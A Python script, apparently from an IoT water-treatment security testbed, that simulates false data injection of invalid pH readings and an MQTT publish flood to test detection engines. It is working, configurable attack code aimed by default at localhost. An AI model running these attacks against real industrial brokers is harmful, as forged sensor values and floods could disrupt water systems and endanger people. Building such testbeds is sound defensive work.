#!/usr/bin/env python3
"""
Objective 3: Attack Telemetry & Network Emitter
Simulates:
1. FDI (False Data Injection) on pH sensor (Acid/Base tampering)
2. DoS (Volumetric Packet Flood) targeting MQTT port 1883
"""

import time
import json
import argparse
import random
import paho.mqtt.client as mqtt


# [Function] _make_client: handles make client
def _make_client(client_id: str) -> mqtt.Client:
    """Execute _make_client (client_id) — handles make client. Internal helper / entry point."""
    # Check: if hasattr(mqtt, 'CallbackAPIVersion')
    if hasattr(mqtt, "CallbackAPIVersion"):
        return mqtt.Client(client_id=client_id, callback_api_version=mqtt.CallbackAPIVersion.VERSION2)
    return mqtt.Client(client_id=client_id)


# [Function] run_fdi_attack: handles run fdi attack
def run_fdi_attack(broker_host="127.0.0.1", broker_port=1883, duration=60, attack_value=2.1):
    """Injects out-of-bounds pH/TDS values over MQTT to test Engine A FDI detection."""
    """Injects chemically invalid pH readings into the MQTT broker."""
    client = _make_client("attacker_fdi_node")
    client.connect(broker_host, broker_port, 60)
    client.loop_start()

    print(f"[*] Starting FDI Attack on topic 'testbed/water/ph_sensor_01' ...")
    print(f"[*] Injecting malicious pH = {attack_value} for {duration} seconds ...")

    start_time = time.time()
    while (time.time() - start_time) < duration:
        payload = {
            "timestamp": time.time(),
            "device_id": "ph_sensor_01",
            "sensor_id": "ph_sensor_01",
            "protocol": "MQTT",
            "observed_property": "pH",
            "value": round(attack_value + random.uniform(-0.05, 0.05), 3),
            "unit": "pH_units",
            "status": "COMPROMISED",
        }
        client.publish("testbed/water/ph_sensor_01", json.dumps(payload), qos=0)
        time.sleep(1.0)  # Normal frequency, malicious payload!

    client.loop_stop()
    client.disconnect()
    print("[+] FDI Attack completed.")


# [Function] run_dos_attack: handles run dos attack
def run_dos_attack(broker_host="127.0.0.1", broker_port=1883, duration=60, rate_pkts_per_sec=500):
    """Generates high-rate MQTT traffic bursts to test Engine B volumetric DoS detection."""
    """Floods the MQTT broker with high-frequency packets."""
    client = _make_client("attacker_dos_flood")
    client.connect(broker_host, broker_port, 60)
    client.loop_start()

    print(f"[*] Starting Volumetric DoS Flood on port {broker_port} ...")
    print(f"[*] Target rate: ~{rate_pkts_per_sec} pkts/sec for {duration} seconds ...")

    start_time = time.time()
    sleep_interval = 1.0 / max(1, rate_pkts_per_sec)
    pkt_count = 0

    while (time.time() - start_time) < duration:
        payload = {
            "flood_id": pkt_count,
            "junk": "X" * 128,
            "timestamp": time.time(),
        }
        client.publish("testbed/water/flood", json.dumps(payload), qos=0)
        pkt_count += 1
        time.sleep(sleep_interval)

    client.loop_stop()
    client.disconnect()
    print(f"[+] DoS Attack completed. Sent {pkt_count} flood packets.")


# Check: if __name__ == '__main__'
if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="Attack Emitter for Objective 3")
    parser.add_argument("--type", choices=["FDI", "DOS"], required=True, help="Attack scenario")
    parser.add_argument("--duration", type=int, default=60, help="Duration in seconds")
    parser.add_argument("--broker", default="127.0.0.1", help="Broker IP")
    parser.add_argument("--port", type=int, default=1883, help="Broker port")
    parser.add_argument("--value", type=float, default=2.1, help="FDI injection value")
    parser.add_argument("--rate", type=int, default=500, help="DoS packet rate per second")
    args = parser.parse_args()

    # Check: if args.type == 'FDI'
    if args.type == "FDI":
        run_fdi_attack(args.broker, args.port, args.duration, args.value)
    # Else-if: if args.type == 'DOS'
    elif args.type == "DOS":
        run_dos_attack(args.broker, args.port, args.duration, args.rate)
